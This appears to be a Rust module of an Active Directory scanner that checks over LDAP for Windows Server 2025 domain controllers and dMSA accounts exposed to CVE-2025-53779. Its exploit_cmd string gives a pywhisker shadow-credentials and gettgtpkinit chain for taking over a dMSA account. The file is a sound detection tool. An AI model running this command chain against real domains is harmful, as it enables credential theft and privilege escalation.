use super::*;

/// CVE-2025-53779: dMSA Ouroboros - Windows Server 2025 Delegated Managed Service Accounts
/// allow an account with write access to its PriorLogonPasswordList to self-escalate via
/// credential extraction. The dMSA default security descriptor does not restrict writes to
/// msDS-KeyCredentialLink, enabling shadow credentials chaining.
/// Mitigation: Apply Microsoft patch from July 2025 patch cycle.
pub(super) async fn check_cve_2025_53779(ctx: &mut CveCheckContext<'_>) -> CveFinding {
    // Detect Windows Server 2025 DCs (dMSA is a Server 2025 feature)
    let dc_entries = ctx
        .ldap
        .search(
            "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=532480))",
            vec!["operatingSystem", "cn"],
        )
        .await
        .unwrap_or_default();

    let has_server_2025 = dc_entries.iter().any(|e| {
        attr_first(e, "operatingSystem")
            .unwrap_or_default()
            .to_lowercase()
            .contains("2025")
    });

    // Check for dMSA objects (msDS-DelegatedManagedServiceAccount)
    let dmsa_entries = ctx
        .ldap
        .search(
            "(objectClass=msDS-DelegatedManagedServiceAccount)",
            vec!["sAMAccountName", "msDS-AllowedToDelegateTo"],
        )
        .await
        .unwrap_or_default();

    let dmsa_count = dmsa_entries.len();

    // Feature presence alone is not proof of vulnerability - exploitation requires write
    // access to the dMSA's PriorLogonPasswordList attribute. Report as HIGH, not CRITICAL,
    // and require patch/behavioral evidence for a confirmed critical rating.
    let (vuln, note) = if has_server_2025 && dmsa_count > 0 {
        (
            true,
            format!(
                "Server 2025 + {} dMSA object(s) detected - CVE-2025-53779 (dMSA Ouroboros): \
             if write access to PriorLogonPasswordList is possible, credential extraction \
             chain via msDS-KeyCredentialLink is feasible. Verify patch state and ACL.",
                dmsa_count
            ),
        )
    } else if has_server_2025 {
        (
            false,
            "Server 2025 detected but no dMSA objects found - dMSA Ouroboros risk is low".into(),
        )
    } else {
        (
            false,
            "No Windows Server 2025 DCs - dMSA is a Server 2025 feature only".into(),
        )
    };

    CveFinding {
        cve: "CVE-2025-53779",
        name: "dMSA Ouroboros (Delegated MSA credential extraction)",
        severity: "HIGH",
        potentially_vulnerable: vuln,
        note,
        exploit_cmd: if vuln {
            Some(format!(
            "# With write access to dMSA PriorLogonPasswordList:\n\
             # 1. Write attacker key to msDS-KeyCredentialLink (shadow creds)\n\
             pywhisker.py -d {domain} -u attacker -p pass --target <dMSA_account> --action add\n\
             # 2. Authenticate as dMSA and extract secrets\n\
             gettgtpkinit.py {domain}/<dMSA_account> -cert-pem cert.pem -key-pem key.pem <dMSA_account>.ccache\n\
             # Reference: Huntress dMSA Ouroboros (July 2025)",
            domain = ctx.domain
        ))
        } else {
            None
        },
        confidence: "POSSIBLE",
    }
}
